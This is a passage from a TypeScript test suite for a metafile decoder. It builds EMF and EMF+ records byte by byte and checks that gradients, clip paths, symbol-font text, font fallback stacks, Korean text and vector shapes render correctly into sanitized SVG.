		const glyphRecSize = 76 + 4;
		const glyphRec = new Uint8Array(glyphRecSize);
		const glv = new DataView(glyphRec.buffer);
		glv.setUint32(0, 84, true);
		glv.setUint32(4, glyphRecSize, true);
		glv.setInt32(36, 10, true);
		glv.setInt32(40, 10, true);
		glv.setUint32(44, 2, true);
		glv.setUint32(48, 76, true);
		glv.setUint32(52, 0x10, true); // ETO_GLYPH_INDEX
		glyphRec.set(new Uint8Array([0x41, 0x00, 0x42, 0x00]), 76);

		// EMR_GRADIENTFILL (118): horizontal rect gradient (0,0)-(200,40), red -> blue, Alpha=0 (ignored per GDI)
		const gradRecSize = 36 + 2 * 16 + 8;
		const gradRec = new Uint8Array(gradRecSize);
		const gv = new DataView(gradRec.buffer);
		gv.setUint32(0, 118, true);
		gv.setUint32(4, gradRecSize, true);
		gv.setUint32(24, 2, true); // nVer
		gv.setUint32(28, 1, true); // nTri
		gv.setUint32(32, 0, true); // GRADIENT_FILL_RECT_H
		// Vertex 0: (0, 0) #ff0000 Alpha=0
		gv.setInt32(36, 0, true);
		gv.setInt32(40, 0, true);
		gv.setUint16(44, 0xff00, true);
		gv.setUint16(46, 0x0000, true);
		gv.setUint16(48, 0x0000, true);
		gv.setUint16(50, 0x0000, true);
		// Vertex 1: (200, 40) #0000ff Alpha=0
		gv.setInt32(52, 200, true);
		gv.setInt32(56, 40, true);
		gv.setUint16(60, 0x0000, true);
		gv.setUint16(62, 0x0000, true);
		gv.setUint16(64, 0xff00, true);
		gv.setUint16(66, 0x0000, true);
		// Mesh: (0, 1)
		gv.setUint32(68, 0, true);
		gv.setUint32(72, 1, true);

		// EMR_ALPHABLEND (114): 2x1 32bpp premultiplied DIB with AC_SRC_ALPHA and SourceConstantAlpha=255
		const bmi = new Uint8Array(40);
		const bmiv = new DataView(bmi.buffer);
		bmiv.setUint32(0, 40, true);
		bmiv.setInt32(4, 2, true); // width
		bmiv.setInt32(8, -1, true); // top-down height=1
		bmiv.setUint16(12, 1, true);
		bmiv.setUint16(14, 32, true); // 32bpp
		bmiv.setUint32(16, 0, true); // BI_RGB
		// Pixel 0: premultiplied BGRA (0, 64, 128, 128) -> RGBA (255, 128, 0, 128)
		// Pixel 1: premultiplied BGRA (200, 100, 50, 255) -> RGBA (50, 100, 200, 255)
		const bits = new Uint8Array([0, 64, 128, 128, 200, 100, 50, 255]);
		const alphaRecSize = 108 + bmi.byteLength + bits.byteLength;
		const alphaRec = new Uint8Array(alphaRecSize);
		const av = new DataView(alphaRec.buffer);
		av.setUint32(0, 114, true);
		av.setUint32(4, alphaRecSize, true);
		av.setInt32(24, 10, true); // xDest
		av.setInt32(28, 60, true); // yDest
		av.setInt32(32, 80, true); // cxDest
		av.setInt32(36, 30, true); // cyDest
		alphaRec[40] = 0; // AC_SRC_OVER
		alphaRec[41] = 0;
		alphaRec[42] = 255; // SourceConstantAlpha
		alphaRec[43] = 1; // AC_SRC_ALPHA
		av.setInt32(44, 0, true); // xSrc
		av.setInt32(48, 0, true); // ySrc
		av.setFloat32(52, 1, true); // xformSrc.eM11
		av.setFloat32(64, 1, true); // xformSrc.eM22
		av.setUint32(84, 108, true); // offBmiSrc
		av.setUint32(88, bmi.byteLength, true);
		av.setUint32(92, 108 + bmi.byteLength, true); // offBitsSrc
		av.setUint32(96, bits.byteLength, true);
		av.setInt32(100, 2, true); // cxSrc
		av.setInt32(104, 1, true); // cySrc
		alphaRec.set(bmi, 108);
		alphaRec.set(bits, 108 + bmi.byteLength);

		// Clip path + EXTSELECTCLIPRGN(RGN_COPY=5, cbRgnData=0) reset
		const beginPath = new Uint8Array(8);
		new DataView(beginPath.buffer).setUint32(0, 59, true);
		new DataView(beginPath.buffer).setUint32(4, 8, true);
		const clipRect = new Uint8Array(24);
		const crv = new DataView(clipRect.buffer);
		crv.setUint32(0, 43, true);
		crv.setUint32(4, 24, true);
		crv.setInt32(8, 0, true);
		crv.setInt32(12, 0, true);
		crv.setInt32(16, 200, true);
		crv.setInt32(20, 100, true);
		const endPath = new Uint8Array(8);
		new DataView(endPath.buffer).setUint32(0, 60, true);
		new DataView(endPath.buffer).setUint32(4, 8, true);
		const selectClipPath = new Uint8Array(12);
		new DataView(selectClipPath.buffer).setUint32(0, 67, true);
		new DataView(selectClipPath.buffer).setUint32(4, 12, true);
		new DataView(selectClipPath.buffer).setUint32(8, 5, true); // RGN_COPY
		const resetClipRgn = new Uint8Array(16);
		const rcv = new DataView(resetClipRgn.buffer);
		rcv.setUint32(0, 75, true); // EMR_EXTSELECTCLIPRGN
		rcv.setUint32(4, 16, true);
		rcv.setUint32(8, 0, true); // cbRgnData = 0 (reset!)
		rcv.setUint32(12, 5, true); // RGN_COPY

		const gdiEmf = buildEmfFromRecords(200, 100, 5080, 2540, [
			beginPath,
			clipRect,
			endPath,
			selectClipPath,
			gradRec,
			resetClipRgn,
			fontRec,
			selectFontRec,
			setTextColorRec,
			setTextAlignRec,
			textRec,
			glyphRec,
			alphaRec,
		]);

		const decoded = decodeMetafileToSvg(gdiEmf, "emf");
		expect(decoded.isFallback).toBe(false);
		expect(decoded.rasterBytes).toBeUndefined();
		expect(decoded.width).toBe(192);
		expect(decoded.height).toBe(96);

		// Verify gradient, clipPath, text, and alpha-blended image all rendered into valid sanitized SVG
		const doc = new DOMParser().parseFromString(decoded.svgString, "image/svg+xml");
		expect(doc.getElementsByTagName("parsererror")).toHaveLength(0);

		const gradients = doc.getElementsByTagName("linearGradient");
		expect(gradients.length).toBeGreaterThanOrEqual(1);
		expect(decoded.svgString).toContain("#ff0000");
		expect(decoded.svgString).toContain("#0000ff");

		const clipPaths = doc.getElementsByTagName("clipPath");
		expect(clipPaths).toHaveLength(1);

		const texts = doc.getElementsByTagName("text");
		expect(texts).toHaveLength(1); // ETO_GLYPH_INDEX skipped
		expect(texts[0]?.textContent).toBe("CV Lecture");
		expect(texts[0]?.getAttribute("fill")).toBe("#1133cc");
		expect(texts[0]?.getAttribute("font-family")).toBe(
			"Arial, 'Helvetica Neue', Helvetica, 'Liberation Sans', sans-serif"
		);
		expect(texts[0]?.getAttribute("font-weight")).toBe("700");
		expect(texts[0]?.getAttribute("font-style")).toBe("italic");
		expect(texts[0]?.getAttribute("text-anchor")).toBe("middle");

		const images = doc.getElementsByTagName("image");
		expect(images).toHaveLength(1);
		const href = images[0]?.getAttribute("href") ?? "";
		expect(href.startsWith("data:image/png;base64,")).toBe(true);
		const pngDecoded = decodePngRgbaPixels(
			base64ToUint8(href.slice("data:image/png;base64,".length))
		);
		expect(pngDecoded.width).toBe(2);
		expect(pngDecoded.height).toBe(1);
		expect(Array.from(pngDecoded.rgba)).toEqual([255, 128, 0, 128, 50, 100, 200, 255]);
	});

	it("renders dense EMR_GRADIENTFILL meshes (4,056 strips + triangle mode) compactly with deduplicated defs", () => {
		const stripCount = 4056;
		const records: Uint8Array[] = [];
		for (let i = 0; i < stripCount; i++) {
			const recSize = 36 + 2 * 16 + 8;
			const rec = new Uint8Array(recSize);
			const v = new DataView(rec.buffer);
			v.setUint32(0, 118, true);
			v.setUint32(4, recSize, true);
			v.setUint32(24, 2, true);
			v.setUint32(28, 1, true);
			v.setUint32(32, 1, true); // GRADIENT_FILL_RECT_V
			const c0 = ((i % 16) * 16) << 8;
			const c1 = ((((i % 16) + 1) * 15) & 0xff) << 8;
			v.setInt32(36, i, true);
			v.setInt32(40, 0, true);
			v.setUint16(44, c0, true);
			v.setUint16(46, c0, true);
			v.setUint16(48, 0xff00, true);
			v.setInt32(52, i + 1, true);
			v.setInt32(56, 200, true);
			v.setUint16(60, c1, true);
			v.setUint16(62, c1, true);
			v.setUint16(64, 0xff00, true);
			v.setUint32(68, 0, true);
			v.setUint32(72, 1, true);
			records.push(rec);
		}
		// Plus a GRADIENT_FILL_TRIANGLE (mode 2) record
		const triRecSize = 36 + 3 * 16 + 12;
		const triRec = new Uint8Array(triRecSize);
		const tv = new DataView(triRec.buffer);
		tv.setUint32(0, 118, true);
		tv.setUint32(4, triRecSize, true);
		tv.setUint32(24, 3, true);
		tv.setUint32(28, 1, true);
		tv.setUint32(32, 2, true); // GRADIENT_FILL_TRIANGLE
		tv.setInt32(36, 0, true);
		tv.setInt32(40, 0, true);
		tv.setUint16(44, 0xff00, true);
		tv.setInt32(52, 100, true);
		tv.setInt32(56, 0, true);
		tv.setUint16(62, 0xff00, true);
		tv.setInt32(68, 50, true);
		tv.setInt32(72, 100, true);
		tv.setUint16(80, 0xff00, true);
		tv.setUint32(84, 0, true);
		tv.setUint32(88, 1, true);
		tv.setUint32(92, 2, true);
		records.push(triRec);

		const denseEmf = buildEmfFromRecords(stripCount, 200, 25400, 12700, records);
		const decoded = decodeMetafileToSvg(denseEmf, "emf");
		expect(decoded.isFallback).toBe(false);
		const doc = new DOMParser().parseFromString(decoded.svgString, "image/svg+xml");
		expect(doc.getElementsByTagName("parsererror")).toHaveLength(0);
		expect(doc.getElementsByTagName("rect")).toHaveLength(stripCount);
		expect(doc.getElementsByTagName("polygon")).toHaveLength(1);
		// Deduplicated linearGradients: at most 16 unique color pairs across 4,056 strips
		expect(doc.getElementsByTagName("linearGradient").length).toBeLessThanOrEqual(16);
	});

	it("normalizes legacy symbol fonts (Symbol, Wingdings, Webdings) to Unicode inside EMF text records", () => {
		const buildFontRec = (handle: number, faceName: string, charSet = 2): Uint8Array => {
			const rec = new Uint8Array(104);
			const v = new DataView(rec.buffer);
			v.setUint32(0, 82, true); // EMR_EXTCREATEFONTINDIRECTW
			v.setUint32(4, 104, true);
			v.setUint32(8, handle, true);
			v.setInt32(12, -20, true); // lfHeight
			v.setInt32(28, 400, true); // lfWeight
			rec[35] = charSet; // lfCharSet
			rec.set(encodeUtf16Le(`${faceName}\0`), 40);
			return rec;
		};
		const buildSelectRec = (handle: number): Uint8Array => {
			const rec = new Uint8Array(12);
			const v = new DataView(rec.buffer);
			v.setUint32(0, 37, true);
			v.setUint32(4, 12, true);
			v.setUint32(8, handle, true);
			return rec;
		};
		const buildTextW = (x: number, y: number, text: string): Uint8Array => {
			const utf16 = pad4(encodeUtf16Le(text));
			const recSize = 76 + utf16.byteLength;
			const rec = new Uint8Array(recSize);
			const v = new DataView(rec.buffer);
			v.setUint32(0, 84, true); // EMR_EXTTEXTOUTW
			v.setUint32(4, recSize, true);
			v.setInt32(36, x, true);
			v.setInt32(40, y, true);
			v.setUint32(44, text.length, true);
			v.setUint32(48, 76, true);
			rec.set(utf16, 76);
			return rec;
		};
		const buildTextA = (x: number, y: number, rawBytes: Uint8Array): Uint8Array => {
			const padded = pad4(rawBytes);
			const recSize = 76 + padded.byteLength;
			const rec = new Uint8Array(recSize);
			const v = new DataView(rec.buffer);
			v.setUint32(0, 83, true); // EMR_EXTTEXTOUTA
			v.setUint32(4, recSize, true);
			v.setInt32(36, x, true);
			v.setInt32(40, y, true);
			v.setUint32(44, rawBytes.byteLength, true);
			v.setUint32(48, 76, true);
			rec.set(padded, 76);
			return rec;
		};

		const emf = buildEmfFromRecords(300, 160, 7620, 4064, [
			buildFontRec(1, "Symbol"),
			buildSelectRec(1),
			buildTextW(10, 20, "a"),
			buildFontRec(2, "Wingdings"),
			buildSelectRec(2),
			buildTextW(10, 50, "\uF0F3"),
			buildTextA(10, 80, new Uint8Array([0x81])), // 0x81 in Wingdings -> ① (U+2460)
			buildFontRec(3, "Webdings"),
			buildSelectRec(3),
			buildTextW(10, 110, "\uF061\uF050\uF061"), // mixed: \uF061 -> ✓, \uF050 unmapped
		]);

		const decoded = decodeMetafileToSvg(emf, "emf");
		expect(decoded.isFallback).toBe(false);
		expect(sanitizeSvgWithReport(decoded.svgString).externalRefsBlocked).toBe(0);

		const doc = new DOMParser().parseFromString(decoded.svgString, "image/svg+xml");
		expect(doc.getElementsByTagName("parsererror")).toHaveLength(0);

		const texts = doc.getElementsByTagName("text");
		expect(texts).toHaveLength(4);

		// 1) Symbol "a" -> Unicode α with serif math Unicode stack (not font-family="Symbol")
		expect(texts[0]?.textContent).toBe("α");
		const symFont = texts[0]?.getAttribute("font-family") ?? "";
		expect(symFont).not.toBe("Symbol");
		expect(symFont).toContain("Cambria Math");
		expect(symFont).toContain("serif");

		// 2) Wingdings "\uF0F3" -> Unicode ⇔ without font-family="Wingdings"
		expect(texts[1]?.textContent).toBe("⇔");
		const wingFont = texts[1]?.getAttribute("font-family") ?? "";
		expect(wingFont).not.toContain("Wingdings");
		expect(wingFont).toContain("Segoe UI Symbol");

		// 3) Wingdings EMR_EXTTEXTOUTA raw 0x81 -> Unicode ①
		expect(texts[2]?.textContent).toBe("①");
		expect(texts[2]?.getAttribute("font-family")).not.toContain("Wingdings");

		// 4) Mixed Webdings run: converted chars use Unicode stack, unmapped \uF050 stays in <tspan font-family="Webdings">
		expect(texts[3]?.textContent).toBe("✓\uF050✓");
		expect(texts[3]?.getAttribute("font-family")).not.toContain("Webdings");
		const tspans = texts[3]?.getElementsByTagName("tspan");
		expect(tspans).toHaveLength(1);
		expect(tspans?.[0]?.getAttribute("font-family")).toBe("Webdings");
		expect(tspans?.[0]?.textContent).toBe("\uF050");
	});

	it("emits cross-platform font fallback stacks and inferred weight/style for TeX, macOS, and Korean EMF fonts", () => {
		const buildFontRec = (
			handle: number,
			faceName: string,
			weight = 400,
			italic = false
		): Uint8Array => {
			const rec = new Uint8Array(104);
			const v = new DataView(rec.buffer);
			v.setUint32(0, 82, true);
			v.setUint32(4, 104, true);
			v.setUint32(8, handle, true);
			v.setInt32(12, -18, true);
			v.setInt32(28, weight, true);
			rec[32] = italic ? 1 : 0;
			rec.set(encodeUtf16Le(`${faceName}\0`), 40);
			return rec;
		};
		const buildSelectRec = (handle: number): Uint8Array => {
			const rec = new Uint8Array(12);
			const v = new DataView(rec.buffer);
			v.setUint32(0, 37, true);
			v.setUint32(4, 12, true);
			v.setUint32(8, handle, true);
			return rec;
		};
		const buildTextW = (y: number, text: string): Uint8Array => {
			const utf16 = pad4(encodeUtf16Le(text));
			const recSize = 76 + utf16.byteLength;
			const rec = new Uint8Array(recSize);
			const v = new DataView(rec.buffer);
			v.setUint32(0, 84, true);
			v.setUint32(4, recSize, true);
			v.setInt32(36, 10, true);
			v.setInt32(40, y, true);
			v.setUint32(44, text.length, true);
			v.setUint32(48, 76, true);
			rec.set(utf16, 76);
			return rec;
		};

		const cases: ReadonlyArray<{ face: string; weight: number; italic: boolean; sample: string }> = [
			{ face: "CMMI10", weight: 400, italic: false, sample: "x" },
			{ face: "CMBX10", weight: 400, italic: false, sample: "v" },
			{ face: "Helvetica Bold", weight: 400, italic: false, sample: "Bold" },
			{ face: "Helvetica Light Oblique", weight: 0, italic: false, sample: "LightObl" },
			{ face: "Apple SD 산돌고딕 Neo 세미볼드체", weight: 400, italic: false, sample: "제목" },
			{ face: "Arial-ItalicMT", weight: 400, italic: false, sample: "ItalicMT" },
			{ face: "Consolas", weight: 400, italic: false, sample: "code()" },
			{ face: "Helvetica Light", weight: 700, italic: false, sample: "ExplicitBold" },
			{ face: "Arial Rounded MT Bold", weight: 400, italic: false, sample: "Rounded" },
		];

		const records: Uint8Array[] = [];
		cases.forEach((c, idx) => {
			records.push(buildFontRec(idx + 1, c.face, c.weight, c.italic));
			records.push(buildSelectRec(idx + 1));
			records.push(buildTextW(20 + idx * 20, c.sample));
		});

		const emf = buildEmfFromRecords(320, 220, 8128, 5588, records);
		const decoded = decodeMetafileToSvg(emf, "emf");
		expect(decoded.isFallback).toBe(false);
		const doc = new DOMParser().parseFromString(decoded.svgString, "image/svg+xml");
		expect(doc.getElementsByTagName("parsererror")).toHaveLength(0);

		const texts = doc.getElementsByTagName("text");
		expect(texts).toHaveLength(cases.length);

		// CMMI10 -> preserves exact name first, math serif fallbacks, inferred italic
		expect(texts[0]?.getAttribute("font-family")).toBe(
			"'CMMI10', 'Latin Modern Math', 'Cambria Math', 'STIX Two Math', 'Times New Roman', serif"
		);
		expect(texts[0]?.getAttribute("font-style")).toBe("italic");
		expect(texts[0]?.getAttribute("font-weight")).toBeNull();

		// CMBX10 -> preserves exact name first, Latin Modern Roman fallback, inferred bold 700
		expect(texts[1]?.getAttribute("font-family")).toBe(
			"'CMBX10', 'Latin Modern Roman', 'Cambria Math', 'Times New Roman', serif"
		);
		expect(texts[1]?.getAttribute("font-weight")).toBe("700");

		// Helvetica Bold -> cross-platform sans stack + weight 700
		expect(texts[2]?.getAttribute("font-family")).toBe(
			"'Helvetica Neue', Helvetica, Arial, 'Liberation Sans', sans-serif"
		);
		expect(texts[2]?.getAttribute("font-weight")).toBe("700");
		expect(texts[2]?.getAttribute("font-style")).toBeNull();

		// Helvetica Light Oblique -> cross-platform sans stack + weight 300 + italic
		expect(texts[3]?.getAttribute("font-family")).toBe(
			"'Helvetica Neue', Helvetica, Arial, 'Liberation Sans', sans-serif"
		);
		expect(texts[3]?.getAttribute("font-weight")).toBe("300");
		expect(texts[3]?.getAttribute("font-style")).toBe("italic");

		// Apple SD 산돌고딕 Neo 세미볼드체 -> Korean sans stack + weight 600
		const koFont = texts[4]?.getAttribute("font-family") ?? "";
		expect(koFont).toContain("'Apple SD Gothic Neo'");
		expect(koFont).toContain("Pretendard");
		expect(koFont).toContain("'Malgun Gothic'");
		expect(koFont).toContain("'Noto Sans KR'");
		expect(koFont).toContain("sans-serif");
		expect(texts[4]?.getAttribute("font-weight")).toBe("600");

		// Arial-ItalicMT -> Arial cross-platform stack + italic
		expect(texts[5]?.getAttribute("font-family")).toBe(
			"Arial, 'Helvetica Neue', Helvetica, 'Liberation Sans', sans-serif"
		);
		expect(texts[5]?.getAttribute("font-style")).toBe("italic");

		// Consolas -> original family first + monospace fallback
		expect(texts[6]?.getAttribute("font-family")).toBe(
			"Consolas, 'Courier New', Menlo, Monaco, monospace"
		);

		// Explicit LOGFONT.weight=700 is NOT overwritten by Light suffix
		expect(texts[7]?.getAttribute("font-weight")).toBe("700");

		// Unknown family with weight suffix preserves exact requested family first
		expect(texts[8]?.getAttribute("font-family")).toBe(
			"'Arial Rounded MT Bold', 'Arial Rounded MT'"
		);
		expect(texts[8]?.getAttribute("font-weight")).toBe("700");
	});

	it("decodes EMR_EXTTEXTOUTA Korean EUC-KR bytes using LOGFONT lfCharSet (HANGEUL_CHARSET = 129)", () => {
		const buildFontRec = (handle: number, faceName: string, charSet: number): Uint8Array => {
			const rec = new Uint8Array(104);
			const v = new DataView(rec.buffer);
			v.setUint32(0, 82, true);
			v.setUint32(4, 104, true);
			v.setUint32(8, handle, true);
			v.setInt32(12, -20, true);
			v.setInt32(28, 400, true);
			rec[35] = charSet;
			rec.set(encodeUtf16Le(`${faceName}\0`), 40);
			return rec;
		};
		const buildSelectRec = (handle: number): Uint8Array => {
			const rec = new Uint8Array(12);
			const v = new DataView(rec.buffer);
			v.setUint32(0, 37, true);
			v.setUint32(4, 12, true);
			v.setUint32(8, handle, true);
			return rec;
		};
		const buildTextA = (y: number, rawBytes: Uint8Array): Uint8Array => {
			const padded = pad4(rawBytes);
			const recSize = 76 + padded.byteLength;
			const rec = new Uint8Array(recSize);
			const v = new DataView(rec.buffer);
			v.setUint32(0, 83, true); // EMR_EXTTEXTOUTA
			v.setUint32(4, recSize, true);
			v.setInt32(36, 10, true);
			v.setInt32(40, y, true);
			v.setUint32(44, rawBytes.byteLength, true);
			v.setUint32(48, 76, true);
			rec.set(padded, 76);
			return rec;
		};

		const emf = buildEmfFromRecords(240, 120, 6096, 3048, [
			buildFontRec(1, "맑은 고딕", 129), // HANGEUL_CHARSET -> euc-kr
			buildSelectRec(1),
			buildTextA(24, new Uint8Array([0xc7, 0xd1, 0xb1, 0xdb])), // "한글"
			buildFontRec(2, "Arial", 0), // ANSI_CHARSET -> windows-1252
			buildSelectRec(2),
			buildTextA(64, new Uint8Array([0x43, 0x61, 0x66, 0xe9])), // "Café"
		]);

		const decoded = decodeMetafileToSvg(emf, "emf");
		expect(decoded.isFallback).toBe(false);
		const doc = new DOMParser().parseFromString(decoded.svgString, "image/svg+xml");
		expect(doc.getElementsByTagName("parsererror")).toHaveLength(0);

		const texts = doc.getElementsByTagName("text");
		expect(texts).toHaveLength(2);
		expect(texts[0]?.textContent).toBe("한글");
		expect(texts[0]?.getAttribute("font-family")).toContain("'Malgun Gothic'");
		expect(texts[0]?.getAttribute("font-family")).toContain("'Noto Sans KR'");
		expect(texts[1]?.textContent).toBe("Café");
	});
});

describe("Composite EMF+ Vector & Image Rendering Engine", () => {
	const u32Buf = (values: readonly number[]): Uint8Array => {
		const out = new Uint8Array(values.length * 4);
		const v = new DataView(out.buffer);
		values.forEach((n, i) => v.setUint32(i * 4, n >>> 0, true));
		return out;
	};
	const f32Buf = (values: readonly number[]): Uint8Array => {
		const out = new Uint8Array(values.length * 4);
		const v = new DataView(out.buffer);
		values.forEach((n, i) => v.setFloat32(i * 4, n, true));
		return out;
	};
	const i16Buf = (values: readonly number[]): Uint8Array => {
		const out = new Uint8Array(values.length * 2);
		const v = new DataView(out.buffer);
		values.forEach((n, i) => v.setInt16(i * 2, n, true));
		return out;
	};

	const buildEmfPlusHeader = (dpiX = 96, dpiY = 96): Uint8Array =>
		buildEmfPlusRecord(0x4001, 0, u32Buf([0xdbc01002, 1, dpiX, dpiY]));
	const buildEmfPlusEof = (): Uint8Array =>
		buildEmfPlusRecord(0x4002, 0, new Uint8Array(0));

	const buildSolidBrushObj = (id: number, argb: number): Uint8Array =>
		buildEmfPlusRecord(0x4008, (1 << 8) | id, u32Buf([0xdbc01002, 0, argb]));

	const buildLinearGradientBrushObj = (
		id: number,
		rect: [number, number, number, number],
		startArgb: number,
		endArgb: number,
		presetStops?: ReadonlyArray<{ pos: number; argb: number }>
	): Uint8Array => {
		const gFlags = presetStops ? 0x04 : 0;
		const head = concatBytes(
			u32Buf([0xdbc01002, 4, gFlags, 0]),
			f32Buf(rect),
			u32Buf([startArgb, endArgb, startArgb, endArgb])
		);
		const opt = presetStops
			? concatBytes(
				u32Buf([presetStops.length]),
				f32Buf(presetStops.map((s) => s.pos)),
				u32Buf(presetStops.map((s) => s.argb))
			)
			: new Uint8Array(0);
		return buildEmfPlusRecord(0x4008, (1 << 8) | id, concatBytes(head, opt));
	};

	const buildPenObj = (
		id: number,
		width: number,
		argb: number,
		opts?: { startCap?: number; join?: number; lineStyle?: number }
	): Uint8Array => {
		let penFlags = 0;
		const optChunks: Uint8Array[] = [];
		if (opts?.startCap !== undefined) {
			penFlags |= 0x0002;
			optChunks.push(u32Buf([opts.startCap]));
		}
		if (opts?.join !== undefined) {
			penFlags |= 0x0008;
			optChunks.push(u32Buf([opts.join]));
		}
		if (opts?.lineStyle !== undefined) {
			penFlags |= 0x0020;
			optChunks.push(u32Buf([opts.lineStyle]));
		}
		const data = concatBytes(
			u32Buf([0xdbc01002, 0, penFlags, 0]), // UnitWorld
			f32Buf([width]),
			...optChunks,
			u32Buf([0xdbc01002, 0, argb]) // embedded SolidColor Brush
		);
		return buildEmfPlusRecord(0x4008, (2 << 8) | id, data);
	};

	const buildPathObj = (
		id: number,
		pts: ReadonlyArray<[number, number]>,
		types: readonly number[]
	): Uint8Array => {
		const coords = pts.flatMap(([x, y]) => [x, y]);
		const data = concatBytes(
			u32Buf([0xdbc01002, pts.length, 0]),
			f32Buf(coords),
			new Uint8Array(types)
		);
		return buildEmfPlusRecord(0x4008, (3 << 8) | id, data);
	};

	const buildFontObj = (
		id: number,
		emSize: number,
		familyName: string,
		opts?: { sizeUnit?: number; styleFlags?: number }
	): Uint8Array => {
		const nameBytes = encodeUtf16Le(familyName);
		const data = concatBytes(
			u32Buf([0xdbc01002]),
			f32Buf([emSize]),
			u32Buf([opts?.sizeUnit ?? 2, opts?.styleFlags ?? 0, 0, familyName.length]),
			nameBytes
		);
		return buildEmfPlusRecord(0x4008, (6 << 8) | id, data);
	};

	const buildStringFormatObj = (id: number, alignment: number, lineAlignment: number): Uint8Array =>
		buildEmfPlusRecord(0x4008, (7 << 8) | id, u32Buf([0xdbc01002, 0, 0x0409, alignment, lineAlignment]));

	const buildDrawImageRec = (
		imgId: number,
		srcRect: [number, number, number, number],
		destRect: [number, number, number, number],
		compressed = false
	): Uint8Array =>
		buildEmfPlusRecord(
			0x401a,
			(compressed ? 0x4000 : 0) | imgId,
			concatBytes(
				u32Buf([0, 2]), // ImageAttributesID=0, SrcUnit=UnitPixel(2)
				f32Buf(srcRect),
				compressed ? i16Buf(destRect) : f32Buf(destRect)
			)
		);

	const buildDrawImagePointsRec = (
		imgId: number,
		srcRect: [number, number, number, number],
		p0: [number, number],
		p1: [number, number],
		p2: [number, number]
	): Uint8Array =>
		buildEmfPlusRecord(
			0x401b,
			imgId,
			concatBytes(
				u32Buf([0, 2]),
				f32Buf(srcRect),
				u32Buf([3]),
				f32Buf([p0[0], p0[1], p1[0], p1[1], p2[0], p2[1]])
			)
		);

	const buildDrawStringRec = (
		fontId: number,
		brushIdOrArgb: number,
		inlineColor: boolean,
		formatId: number,
		layoutRect: [number, number, number, number],
		text: string
	): Uint8Array =>
		buildEmfPlusRecord(
			0x401c,
			(inlineColor ? 0x8000 : 0) | fontId,
			concatBytes(
				u32Buf([brushIdOrArgb, formatId, text.length]),
				f32Buf(layoutRect),
				encodeUtf16Le(text)
			)
		);

	const buildDrawDriverStringRec = (
		fontId: number,
		brushIdOrArgb: number,
		inlineColor: boolean,
		optsFlags: number,
		text: string,
		positions: ReadonlyArray<[number, number]>,
		matrix?: readonly number[]
	): Uint8Array =>
		buildEmfPlusRecord(
			0x4036,
			(inlineColor ? 0x8000 : 0) | fontId,
			concatBytes(
				u32Buf([brushIdOrArgb, optsFlags, matrix ? 1 : 0, text.length]),
				encodeUtf16Le(text),
				f32Buf(positions.flatMap(([x, y]) => [x, y])),
				matrix ? f32Buf(matrix) : new Uint8Array(0)
			)
		);

	it("renders composite EMF+ vector shapes, linear gradients, Bezier paths, rotated ellipses, pies, and dashed lines", () => {
		const emf = buildEmfFromRecords(200, 120, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				// Background Clear (#f8fafc)
				buildEmfPlusRecord(0x4009, 0, u32Buf([0xfff8fafc])),
				// FillRects with inline semi-transparent ARGB (0x802266cc) + compressed int16 rect
				buildEmfPlusRecord(0x400a, 0x8000 | 0x4000, concatBytes(u32Buf([0x802266cc, 1]), i16Buf([10, 10, 60, 30]))),
				// Dashed round-cap Pen #1
				buildPenObj(1, 2, 0xff112233, { startCap: 2, join: 2, lineStyle: 1 }),
				// Closed DrawLines polygon with Pen #1 (int16 points)
				buildEmfPlusRecord(0x400d, 0x4000 | 0x2000 | 1, concatBytes(u32Buf([3]), i16Buf([10, 50, 70, 50, 40, 90]))),
				// Rotated FillEllipse -> must emit 4-arc cubic Bezier <path> (not axis-aligned <ellipse>)
				buildEmfPlusRecord(0x402f, 0, f32Buf([30])),
				buildEmfPlusRecord(0x400e, 0x8000, concatBytes(u32Buf([0xffe11d48]), f32Buf([90, 10, 50, 24]))),
				buildEmfPlusRecord(0x402b, 0, new Uint8Array(0)),
				// 3-stop LinearGradient Brush #2
				buildLinearGradientBrushObj(2, [100, 50, 80, 50], 0xffff0000, 0xff0000ff, [
					{ pos: 0, argb: 0xffff0000 },
					{ pos: 0.5, argb: 0xff00ff00 },
					{ pos: 1, argb: 0xff0000ff },
				]),
				// Bezier Path #3 (Start + 3 Bezier points with CloseSubpath 0x83)
				buildPathObj(3, [[100, 90], [120, 40], [160, 40], [180, 90]], [0x00, 0x03, 0x03, 0x83]),
				// FillPath #3 with LinearGradient Brush #2, then DrawPath #3 with Pen #1
				buildEmfPlusRecord(0x4014, 3, u32Buf([2])),
				buildEmfPlusRecord(0x4015, 3, u32Buf([1])),
				// FillPie (0..90 deg) + DrawArc (90..180 deg) + DrawBeziers
				buildEmfPlusRecord(0x4010, 0x8000, concatBytes(u32Buf([0xff10b981]), f32Buf([0, 90, 140, 10, 40, 40]))),
				buildEmfPlusRecord(0x4012, 1, f32Buf([90, 180, 140, 10, 40, 40])),
				buildEmfPlusRecord(0x4019, 1, concatBytes(u32Buf([4]), f32Buf([5, 105, 25, 95, 45, 115, 65, 105]))),
				buildEmfPlusEof(),
			]),
		]);

		expect(tryDecodeEmfPlusImage(emf)).toBeNull();

		const decoded = decodeMetafileToSvg(emf, "emf");
		expect(decoded.isFallback).toBe(false);
		expect(decoded.rasterBytes).toBeUndefined();
		expect(sanitizeSvgWithReport(decoded.svgString).externalRefsBlocked).toBe(0);

		const doc = new DOMParser().parseFromString(decoded.svgString, "image/svg+xml");
		expect(doc.getElementsByTagName("parsererror")).toHaveLength(0);

		// Clear + FillRects -> 2 rects
		const rects = Array.from(doc.getElementsByTagName("rect"));
		expect(rects.some((r) => r.getAttribute("fill") === "#f8fafc")).toBe(true);
		const blueRect = rects.find((r) => r.getAttribute("fill") === "#2266cc");
		expect(blueRect).toBeDefined();
		expect(blueRect?.getAttribute("fill-opacity")).toBe("0.502");

		// LinearGradient in <defs> with 3 stops and diagonal rect endpoints (100,50) -> (180,100)
		const grads = doc.getElementsByTagName("linearGradient");
		expect(grads).toHaveLength(1);
		expect(grads[0]?.getAttribute("x1")).toBe("100");
		expect(grads[0]?.getAttribute("y1")).toBe("50");
		expect(grads[0]?.getAttribute("x2")).toBe("180");
		expect(grads[0]?.getAttribute("y2")).toBe("100");
		const stops = grads[0]?.getElementsByTagName("stop");
		expect(stops).toHaveLength(3);
		expect(stops?.[0]?.getAttribute("stop-color")).toBe("#ff0000");
		expect(stops?.[1]?.getAttribute("stop-color")).toBe("#00ff00");
		expect(stops?.[2]?.getAttribute("stop-color")).toBe("#0000ff");

		// Rotated ellipse emitted as Bezier <path>, not <ellipse>
		expect(doc.getElementsByTagName("ellipse")).toHaveLength(0);
